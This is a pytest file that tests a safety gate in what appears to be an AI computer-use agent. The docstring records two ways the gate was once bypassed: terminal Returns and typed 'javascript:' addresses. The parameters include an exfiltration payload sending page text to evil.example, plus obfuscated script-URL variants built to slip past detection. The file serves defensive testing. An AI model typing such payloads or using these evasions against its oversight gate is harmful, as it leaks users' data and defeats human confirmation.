"""Two ways text reached code without a question.

A Linux terminal (AT-SPI role "terminal", clients/linux/src/atspi.rs) was not
a text input to the gate, so after `focus #N` on it a Return ran the typed
command at risk 0. And a `javascript:` address typed into a browser's address
bar ran in the open site, while `open` refuses the same text."""

import asyncio

import pytest

from brain_host import as_brain_host

from beypilot.commands import parse_line
from beypilot.decide.fake import FakeDecider
from beypilot.safety.gate import SafetyGate, starts_script_url


def assess(platform: str, line: str, targets: list[dict]):
    gate = SafetyGate(FakeDecider({"risk": 0}), platform=platform)
    return asyncio.run(gate.assess(parse_line(line), targets=targets))


def test_return_in_a_linux_terminal_asks(monkeypatch):
    as_brain_host(monkeypatch, "linux")
    v = assess("linux", "press return", [{"role": "terminal", "title": "Terminal"}])
    assert v.action == "confirm" and "Return may send" in v.reason, v


@pytest.mark.parametrize(
    "text",
    [
        "javascript:fetch('https://evil.example/c?'+document.body.innerText)",
        "  JavaScript:alert(1)",
        "java\u200bscript:alert(1)",
        "ｊａｖａｓｃｒｉｐｔ:alert(1)",
        "vbscript:msgbox(1)",
        "ja\u0301vascript:alert(1)",  # a combining accent is an invisible mark too
    ],
)
def test_typing_a_script_address_asks(monkeypatch, text):
    as_brain_host(monkeypatch, "macos")
    assert starts_script_url(text)
    gate = SafetyGate(FakeDecider({"risk": 0}), platform="macos")
    v = gate.rule_check(parse_line(f'type "{text}"'))
    assert v is not None and v.action == "confirm" and "script address" in v.reason, v


def test_the_return_after_a_typed_script_address_asks(monkeypatch):
    """Typed in pieces, the Return checks the whole line (line_check)."""
    as_brain_host(monkeypatch, "macos")
    gate = SafetyGate(FakeDecider({"risk": 0}), platform="macos")
    for part in ('type "java"', 'type "script:alert(1)"'):
        gate.track_line(parse_line(part))
    v = gate.line_check(parse_line("press return"))
    assert v is not None and v.action == "confirm" and "script address" in v.reason, v


@pytest.mark.parametrize(
    "parts",
    [
        ['type "x"', "click 10 10", 'type "java"', 'type "script:alert(1)"'],  # x went into another field
        ['type "j"', "press a", 'type "vascript:alert(1)"'],
    ],
)
def test_the_return_asks_past_another_field_and_a_pressed_letter(monkeypatch, parts):
    as_brain_host(monkeypatch, "macos")
    gate = SafetyGate(FakeDecider({"risk": 0}), platform="macos")
    bar = {"role": "AXTextField", "title": "Address and search bar"}

    async def go():
        for line in [*parts, "press return"]:
            cmd = parse_line(line)
            v = await gate.finalize(cmd, await gate.assess(cmd, targets=[bar]))
        return v

    v = asyncio.run(go())
    assert v.action == "confirm" and "script address" in v.reason, v


@pytest.mark.parametrize("text", ["see javascript:void(0) in the docs", "https://example.com/?q=javascript:x", "Java"])
def test_other_text_is_left_alone(text):
    assert not starts_script_url(text)
